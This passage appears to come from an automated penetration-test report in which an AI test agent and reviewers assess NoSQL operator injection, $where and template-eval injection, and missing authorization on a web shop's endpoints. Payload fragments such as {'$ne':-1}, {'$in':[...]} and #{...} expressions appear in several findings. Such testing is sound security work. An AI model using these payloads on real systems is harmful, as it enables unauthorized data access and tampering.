not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- variant-001: The presentation's own 'quotes' field is left empty, and the composed_presentation notes that marks 1 and 2 from the original composition did not actually appear in the decoded request text for steps 12/13.
- variant-001: composed_presentation.left_out references 'mark 1' and 'mark 2' without explaining to a reader what those marks were meant to highlight or why they didn't match.
```

</details>

<a id="details-t-092"></a>
<details>
<summary>T-092: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The error_probe control confirmed that the 'id' field in PATCH /rest/products/reviews is spliced unsanitized into the MongoDB filter: an unbalanced $regex operator caused a backend engine error (status 500) twice, while the balanced counterpart succeeded (status 200) twice, proving the input reaches the query engine as a live operator rather than literal data. Combined with the source at updateProductReviews.ts:18 showing req.body.id used directly as the _id filter with multi:true and no author check, this demonstrates the NoSQL operator injection described in the finding: an attacker-controlled object operator (e.g. $ne) in the id field would match and overwrite reviews regardless of ownership.
```

**Other observations** (not verified)

```text
Source confirms multi:true update with no ownership check, consistent with engine-level injection proof.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/:id
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/track-order/:id
  hypothesis: The id parameter is interpolated unsanitized into a $where JS expression, so breaking out of the quoted
    literal with a true predicate returns all orders while a false predicate returns none.
- step: 15
  path: /rest/track-order/:id
  hypothesis: The id is spliced unsanitized into a $where JS predicate; js_predicate_template proves injection by
    generating fresh true/false predicates whose controls split responses consistently.
```

**Test agent's explanation** (not proof)

```text
The error-probe control (step 3) showed a single-quote break caused a backend engine error, consistent with unsanitized string interpolation into the $where clause, but the balanced-quote counter-control (step 4) was refused by the tool as an out-of-scope ambiguous path, so the error-probe comparison could not be completed. The boolean js_predicate_template experiment (steps 15-26) required a baseline orderId that a test identity could read to observe a true/false split via && composition, but account-1's order history is empty (step 32), so no such baseline exists, and the chosen baseline 'nonexistentorder123' matched no record, producing identical responses across all true/false controls (lengths all 96 or all 63/920/57, with no two-class split tied to a readable record). No OR-based template could be used per tool constraints. Without a readable baseline record or a completed error-probe control pair, the available evidence (engine error on quote-break) is suggestive but does not meet the confirmation bar; it also does not establish a negative result since the && controls never had a valid baseline to split. Reporting inconclusive.
```

**Other observations** (not verified)

```text
A single quote in the id path parameter produced a 500 engine error (step 3), consistent with breaking out of the $where string literal.
account-1 has no stored orders (step 32), so no readable baseline orderId was available to construct a true/false behavioral split for the && predicate template.
The balanced-quote counter-control for the error probe was refused by the tool due to path-ambiguity encoding restrictions (step 4), leaving the error-probe comparison incomplete.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the controls stopped at step 4, where control 'balance ' #1' got no answer
Experiment without proof: the true and false predicates did not separate the observation into two classes; with && the predicates only keep or suppress the record the baseline finds, so the baseline must find one the identity can read, such as an id from a recorded answer; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). A quote-breaking payload with OR-true predicate returned multiple orders including admin order data, consistent with $where injection breaking out of the quoted literal, but per proof contract this is negative-only evidence, not confirmation.
QA interpretation from review 1. Step 26 (open). The && template approach could not separate true/false predicate outcomes because baseline 'nonexistentorder123' matched no stored record; whether a baseline matching a real accessible order would produce a clean split remains untested.
QA interpretation from review 2. Step 3 (observed). A single-quote probe on the id path parameter produced a backend engine error (500), consistent with unsanitized interpolation into the $where JS expression.
QA interpretation from review 2. Step 32 (observed). account-1's order-history is empty, establishing that no test-identity-readable orderId exists to serve as a baseline for the && boolean predicate split, which explains why the js_predicate_template experiment (steps 15-26) could not produce a two-class separation.
QA interpretation from review 2. Step 4 (open). The balanced-quote negative control needed to complete the error-probe comparison was refused by the tool as an out-of-scope ambiguous path, and no alternative encoding was attempted, leaving that confirmation route unresolved.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-091"></a>
<details>
<summary>T-091: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: id accepts a Mongo operator object like {"$ne":-1} which matches an existing review and succeeds (returning
    a field like likesCount), while a non-matching literal id -1 returns a Not found error; this behavioural difference
    proves NoSQL operator injection on the write path.
- step: 13
  path: /rest/products/reviews
  hypothesis: id as a raw JSON field accepts a Mongo operator object such as {$ne:-1} matching real reviews (success),
    while a non-matching literal id -1 fails (not found); this is NoSQL operator injection on the write path.
- step: 16
  path: /rest/products/reviews
  hypothesis: id as a raw JSON field accepts a Mongo operator object such as {$in:[...]} that matches an existing
    review's _id (success), while a value that doesn't match any real id fails (not found); this is NoSQL operator
    injection on the write path.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The route's id field was confirmed to accept a raw JSON value (baseline X292BETASx87HeWyA with marker succeeded, step 17), but the generated true-control object {"$in":[...]} on the same already-liked review returned 403 'Not allowed' (step 18), which is the application's own like-once business logic, not a rejection of the operator syntax. This prevented completing the required set of repeated true/false controls needed to establish the behavioural-difference proof (only 1 of 2 baseline, 1 of 2 true, 0 of 2 false observed) before the decision budget ran out. The control-character probe (steps 4-7) also did not raise a distinguishing engine error. No confirmed behavioural split between injected-operator and literal-id requests was established, and no further requests remain to retry with a fresh, not-yet-liked review id to avoid the 403 collision. Earlier proof attempt was not accepted: repeat every declared control at least twice using distinct requests; so far baseline 1 of 2, positive 1 of 2, negative 0 of 2, positive_other 0 of 2, negative_other 0 of 2
```

**Other observations** (not verified)

```text
Baseline write with literal id succeeded (200) while $in-operator write against the same already-liked review returned 403 Not allowed, which is consistent with normal like-once logic rather than injection rejection.
The regex-based control-character probe (steps 4-7) produced no engine error, so SQL/NoSQL-style error-based confirmation was not available for this input.
Budget was exhausted before a fresh, unliked review id could be used to avoid the 403 collision and complete the required control repetitions.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 14, where control 'baseline #1' got HTTP 404: the path or the baseline does not reach the handler
Experiment without proof: the controls stopped at step 18, where control 'true #1' was refused (HTTP 403)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 17 (observed). A literal id matching a real review returns 200 with modified:1, confirming the baseline input reaches the findOne/update sink and succeeds when the value matches an existing document.
QA interpretation from review 1. Step 18 (observed). Submitting the same id as an operator object {$in:[...]} against the now-already-liked review returns 403 'Not allowed' rather than 404 'Not found' or a cast/type error, indicating the operator object was evaluated by Mongo and matched the same document (same business-logic branch as a literal match), consistent with operator injection reaching the sink, though the test agent could not re-run this against a fresh not-yet-liked review to cleanly separate the 'matched' signal from the 'not matched' signal before the budget ran out.
QA interpretation from review 1. Step 15 (open). The negative-control literal '-1' returned 404 before reaching the handler's business logic check, so the required literal/operator split for the negative control was never directly observed, leaving one leg of the 2x2 control matrix unconfirmed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-090"></a>
<details>
<summary>T-090: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 12
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unvalidated into findOne/update filters; an operator object like {"$gt":""}
    should match a review and succeed the like (returning a modified result), while a baseline nonexistent string
    id fails with 404, revealing NoSQL operator injection.
- step: 17
  path: /rest/products/reviews
  hypothesis: 'req.body.id passed unvalidated into findOne/update filters: baseline using a real review _id should
    like it (200, nModified=1); $in operator controls containing/excluding that real id should split true/false
    responses the same way, proving operator injection.'
```

**Test agent's explanation** (not proof)

```text
Source shows req.body.id passed unvalidated into findOne/update _id filters (routes/likeProductReviews.ts:25), consistent with NoSQL operator injection. A control-character probe on this input found no engine error (steps 5-8). The declared boolean experiment with a real review id as baseline returned 200 (step 18, liking succeeded), while the $in-operator true control on the same id returned 403 'Not allowed' (step 19) instead of the 404 'Not found' seen for a nonexistent plain id baseline (step 13) — consistent with the operator object matching the document via findOne, but the experiment could not complete its full true/false control set (only one true control was obtained before the generated set stopped, no false-control pair was exercised, and the confound of account-1 having already liked the only candidate review was never resolved) before the test budget was exhausted. This does not meet the required stable two-class split needed to confirm injection.
```

**Other observations** (not verified)

```text
Step 19 (id={"$in":["Pj3MBAPk369PahbxH"]}) returned 403 'Not allowed' rather than 404, which per source is only reachable after a successful findOne match — a signal the operator object matched a real document, but insufficient alone as confirmed proof without completed true/false control pairs.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'baseline #1' got HTTP 404: the path or the baseline does not reach the handler
Experiment without proof: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 18 (observed). Baseline POST with real review _id as a plain string succeeded (200, modified:1), establishing normal like behavior and a known liked-by-account-1 review.
QA interpretation from review 1. Step 19 (open). POST with id replaced by {$in:[realId]} returned 403 'Not allowed' instead of 404; this status is only reachable if findOne matched a document, which is not analyzed as a potential partial confirmation signal in the proposed inconclusive verdict.
QA interpretation from review 2. Step 18 (observed). Baseline with real review id Pj3MBAPk369PahbxH returned 200 and incremented likesCount, establishing the true-path success signature.
QA interpretation from review 2. Step 19 (observed). Replacing id with operator object {$in:[Pj3MBAPk369PahbxH]} returned 403 'Not allowed' rather than 404, which is only reachable if findOne matched a real document via the operator — suggestive but confounded because account-1 had already liked that review in step 18.
QA interpretation from review 2. Step 14 (open). The declared two-context boolean split (true/false $in controls) could not be completed: the negative control's baseline review had not yet been established as reachable, and the budget (remaining_test_steps:0) was exhausted before a clean true/false pair could be run on an unliked review.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'username is eval()''d server-side and rendered by pug; embedding marker literal plus an arithmetic
    expression inside #{...} should cause GET /profile to display the computed sum alongside the marker.'
```

**Test agent's explanation** (not proof)

```text
POST /profile with username containing #{...} expressions is persisted and later eval()'d server-side when GET /profile renders the Pug template. Boolean injection controls with distinct arithmetic expressions inside #{'vrfec03e72e-'+(expr)} produced stable, reproducible response-length classes matching true/false predicate outcomes across two repeated runs (lengths 5138 for multiplication/true, 5135 for addition/false, consistently differing from baseline 5112), confirming server-side code execution via eval on the username field.
```

**Other observations** (not verified)

```text
Config requires usernameXssChallenge enabled; observed behavior on this target confirms it was active.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Stopped after 1 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence review stopped: quote not present in recorded evidence.

Open issues:
- T-006: The rationale frames this as a 'boolean injection' / 'true/false predicate' test relying on response-length classes, but the actual recorded excerpts (steps 40, 42, 44) show something stronger and more direct: the rendered page literally d…
- T-006: The 'kind: boolean' and 'form: computed-expression' metadata combined with the boolean-predicate narrative in the rationale conflicts with the plain arithmetic-substitution evidence shown in the excerpts, making it unclear to a reader whet…
```

</details>

<a id="details-t-057"></a>
<details>
<summary>T-057: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-056"></a>
<details>
<summary>T-056: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 21
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated server-side by notevil; embedding the marker as a no-op prefix with a
    harmless arithmetic expression should be evaluated if the rce challenge branch is active, proving code evaluation
    on attacker input.
- step: 24
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated server-side by notevil; wrapping the marker and arithmetic in parentheses
    forms a valid comma-expression statement, proving code evaluation on attacker input.
- step: 27
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated server-side by notevil; appending the marker as a trailing JS comment
    keeps the arithmetic expression valid while embedding the marker in the request, proving code evaluation on
    attacker input.
```

**Other observations** (not verified)

```text
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: the controls stopped at step 22, where control 'baseline #1' got HTTP 500: the template does not form a valid statement there
Experiment without proof: the controls stopped at step 25, where control 'baseline #1' got HTTP 500: the template does not form a valid statement there
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-082"></a>
<details>
<summary>T-082: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: body.orderLinesData is passed to notevil eval; if the RCE challenge is enabled, a harmless arithmetic
    expression will be evaluated server-side and the result could be exfiltrated via error/response, proving code
    evaluation injection.
- step: 24
  path: /b2b/v2/orders
  hypothesis: orderLinesData is passed directly to notevil eval as a raw JS expression (not a string template);
    a bare arithmetic expression should evaluate successfully (200) while an invalid one errors, but the result
    is never reflected in the response.
```

**Test agent's explanation** (not proof)

```text
The route POST /b2b/v2/orders passes body.orderLinesData to notevil's eval only when the rceChallenge or rceOccupyChallenge flag is enabled (routes/b2bOrder.ts:17-23); otherwise it falls into the else-branch that ignores orderLinesData entirely. All requests sent with varying orderLinesData content (arithmetic expressions, control-character probes, template placeholders) returned identical HTTP 200 status and identical 106-byte response bodies regardless of the input's validity or value, which is the behavior expected from the else-branch (challenge disabled) rather than from the eval branch - a syntactically invalid expression like '4972*3135_x' or an engine-error control would be expected to produce different output if the eval path were live. No distinguishing engine error, timing difference, or evaluated-result leak was observed across baseline/true/false control pairs (steps 25-34) or the error-probe controls (steps 3-18, which uniformly 500'd for both break and balance variants, inconsistent with selective syntax breakage). This is consistent with the vulnerable code path being inactive in this deployment (challenge flag not enabled), which is a missing prerequisite rather than a disproof of the sandbox-escape risk itself. No code evaluation effect could be demonstrated.
```

**Other observations** (not verified)

```text
All POST /b2b/v2/orders responses were identical (200, 106 bytes) across all tested orderLinesData values, suggesting the rceChallenge/rceOccupyChallenge flag gating the vulnerable eval branch is disabled in this deployment.
Error-probe controls (steps 3-18) uniformly returned 500 for both break and balanced variants, which does not evidence a selective syntax break in a live eval sandbox.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: the controls stopped at step 22, where control 'true #1' got HTTP 500: the template does not form a valid statement there
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 21 (observed). Identical 200/106-byte response for baseline and arithmetic payloads indicates the response is not derived from eval output, consistent with the else-branch (challenge flag disabled) handling all requests.
QA interpretation from review 1. Step 25 (observed). True/false control pairs (multiply vs add) for two independent value sets produced identical status/length across all variants, showing no observable differentiation attributable to expression evaluation.
QA interpretation from review 1. Step 23 (open). Template-wrapped expressions threw notevil engine errors (500), confirming the eval call is reached syntactically, but no live evaluation effect (result leak, timing, or branch difference) could be isolated from the disabled-challenge else-path.
QA interpretation from review 1. Step 36 (open). The explicit check_prerequisite call to formally record the disabled-flag condition failed due to a schema error and was not retried within the remaining budget, leaving the prerequisite finding based on inference rather than a recorded prerequisite check.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-058"></a>
<details>
<summary>T-058: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: A non-admin token can read another user's record by id via GET /api/Users/:id, with no owner check.
```

**Test agent's explanation** (not proof)

```text
GET /api/Users/:id requires only a valid JWT with no owner/role check. account-1 (id 2) could read account-2's record (id 3) and vice versa; without a role the same request returns 401 confirming auth is required but no ownership check exists once authenticated.
```

**Other observations** (not verified)

```text
GET /api/Users (list) returns identical data regardless of caller, further confirming no access scoping on the Users collection endpoints.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). account-2 (user id 3) successfully fetched /api/Users/2, which is account-1's own record, returning 200 with account-1's full user data (email, role, profileImage, etc.), demonstrating cross-user read with no ownership check.
QA interpretation from review 1. Step 7 (observed). Request to /api/Users/2 without a token returns 401, confirming the negative control that authentication is required but no further ownership check exists once a valid token is presented.
QA interpretation from review 1. Step 9 (observed). account-2 also reads its own record (id 3) successfully, establishing a baseline for comparison against the cross-account read in step 8.
```

#### Evidence review

Needs-attention after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
The remaining issues concern what the Verifier renders itself; the test agent cannot change them, so no correction round was started.

Open issues:
- v1: A composed_presentation block with composed_by:'test-agent' and a summary describing the HTTP proof is present, but no images or panels were actually supplied (both arrays empty).
```

</details>

<a id="details-t-068"></a>
<details>
<summary>T-068: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks authorization; an unauthenticated request can modify a product created
    by account-1.
```

**Test agent's explanation** (not proof)

```text
Unauthenticated PUT to /api/Products/:id successfully changed the description field of account-1's product to second_marker, and the owner's subsequent GET read back the changed value, proving the PUT route lacks authorization enforcement.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-1 created product 57 with marker description via authenticated POST, establishing ownership.
QA interpretation from review 1. Step 3 (observed). account-1 read back the marker value, confirming baseline state before the unauthorized change.
QA interpretation from review 1. Step 4 (observed). An unauthenticated PUT (no role/token) to /api/Products/57 succeeded with 200 and changed the description to second_marker, demonstrating missing authorization on the write path.
QA interpretation from review 1. Step 5 (observed). account-1's subsequent GET shows the second_marker persisted, proving the unauthorized write took effect on the owner's record.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-069"></a>
<details>
<summary>T-069: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks auth/role check, so another account (or unauthenticated) can modify a
    product created by account-1.
```

**Test agent's explanation** (not proof)

```text
account-1 created a product with the marker (step 2), read it back (step 3). account-2 (no ownership relation, no special role) successfully changed it via PUT /api/Products/58 with second_marker (step 4), and account-1's subsequent read shows account-2's change took effect (step 5). This proves the PUT route has no auth/ownership check allowing cross-account modification.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-1 created product id 58 with marker, establishing a baseline record.
QA interpretation from review 1. Step 4 (observed). account-2, a distinct non-privileged signed-in identity with no ownership or admin role, successfully modified product 58 via PUT, changing name/description/price.
QA interpretation from review 1. Step 5 (observed). account-1's follow-up read confirms account-2's unauthorized write persisted, showing the lack of any role/ownership check on the PUT route.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-109"></a>
<details>
<summary>T-109: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /support/logs/access.log.2026-12-22
  hypothesis: The access log file under /support/logs/:file is served without authentication; an authenticated account
    and an unauthenticated caller should get identical content, while a neighboring random path should not.
```

**Test agent's explanation** (not proof)

```text
The /support/logs/:file route serves access log files without authentication. The same log file returned identical 200 content (length 28445) for an authenticated account-1 request and for an unauthenticated request, while an unrelated random path returned 404. This confirms the route requires no credentials, exposing access logs containing client IPs, request URLs and query strings to anonymous callers.
```

**Other observations** (not verified)

```text
Finding confirms CWE-552 (sensitive directory browsable/downloadable without auth) as per server.ts:306 route registration for serveLogFiles.
Prerequisite read: GET /support/logs/, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Authenticated account-1 request to the access log file returns 200 with length 28445.
QA interpretation from review 1. Step 8 (observed). Unauthenticated request to the same access log file returns identical 200 status and length 28445, with body content showing real access log entries containing client IPs, request URLs, and query strings - confirming sensitive data is exposed without any credential.
QA interpretation from review 1. Step 9 (observed). A neighboring random, non-existent path under the same route returns 404, serving as a control that confirms the 200 response for the real log file is specific to that resource and not a generic catch-all.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-133"></a>
<details>
<summary>T-133: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: Any authenticated normal user can call GET /rest/user/authentication-details and receive all users'
    records, which should be restricted to privileged/admin access only.
```

**Test agent's explanation** (not proof)

```text
account-1 (normal user) received an identical response (status 200, length 8982) to the admin-1 privileged account for GET /rest/user/authentication-details, as did account-2. Unauthenticated request got 401, and an unrelated random path returned 500, showing the identical response is specific to this endpoint and not a generic default. This confirms the access-control violation: any authenticated user, not just admin, can read all users' authentication details.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). admin-1 received 200 with full dataset (length 8982) for /rest/user/authentication-details.
QA interpretation from review 1. Step 3 (observed). account-1 (non-privileged) received an identical 200/8982 response, matching the admin response exactly.
QA interpretation from review 1. Step 4 (observed). account-2 (non-privileged) also received an identical 200/8982 response, corroborating cross-account reproducibility.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request returned 401, ruling out anonymous/public access and showing the endpoint does enforce authentication, just not authorization level.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-003"></a>
<details>
<summary>T-003: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id
  hypothesis: PUT /api/BasketItems/:id updates an item by id alone, allowing another logged-in user to modify an
    item belonging to account-1's basket without ownership verification.
```

**Test agent's explanation** (not proof)

```text
The access-control plan for PUT /api/BasketItems/:id was accepted, requiring account-1 to create a basket item carrying the marker via POST /api/BasketItems, then have another account PUT it with second_marker, then re-read. However every attempt to create the marked item failed: BasketId validation returned 401 'Invalid BasketId' when the marker was placed in auxiliary fields, and stock/quantity limits (400 errors) blocked valid attempts when the marker was placed in the quantity field. The budget was exhausted (1 decision, 1 request action remaining) before a successful marker-bearing creation could be achieved, so the required owner write, owner read-back, cross-account change, and final owner read could not be completed. No read ever showed cross-account access to another user's basket item, so no positive evidence of the IDOR was observed either; source at basketItems.ts:42 does show a pattern consistent with the described flaw (ownership check on basketIds[0] but save uses basketIds[last]), but this is read_source analysis, not runtime proof.
```

**Other observations** (not verified)

```text
Source at routes/basketItems.ts lines ~33-40 matches the finding's described pattern: ownership check validates basketIds[0] while the saved BasketId uses basketIds[last], consistent with the claimed duplicate-key bypass, but this was not demonstrated at runtime within budget.
Attempts to create a basket item bearing the required marker were blocked by unrelated business logic (stock limits, per-product quantity caps) and by the BasketId ownership check itself when marker values were placed in BasketId-adjacent fields.
Budget constraints (decisions and request actions) were exhausted before the full owner-create / cross-account-change / owner-reread proof chain could be executed.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). GET /rest/basket/1 as account-1 confirms basket 1 belongs to UserId 1 and contains a pre-existing item (Apple Juice), establishing the owner baseline but not a marker-bearing item.
QA interpretation from review 1. Step 5 (open). Repeated attempts (steps 5,8,9,10) to create a marker-bearing basket item via POST /api/BasketItems were blocked by stock/quantity validation (400 errors) unrelated to the IDOR check itself, so the write-marker/read-back/cross-account-change/owner-reread chain required by the proof contract was never completed.
QA interpretation from review 1. Step 7 (observed). Placing the marker outside quantity/ProductId fields triggered the BasketId ownership check (401 Invalid BasketId) at the first-value check in basketItems.ts, consistent with source but not proof of the last-value save bypass.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-047"></a>
<details>
<summary>T-047: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id
  hypothesis: Basket retrieval returns another user's basket without ownership check; account-2's basket should
    be unreadable by account-1 and unauthenticated, but readable to account-2 itself.
```

**Test agent's explanation** (not proof)

```text
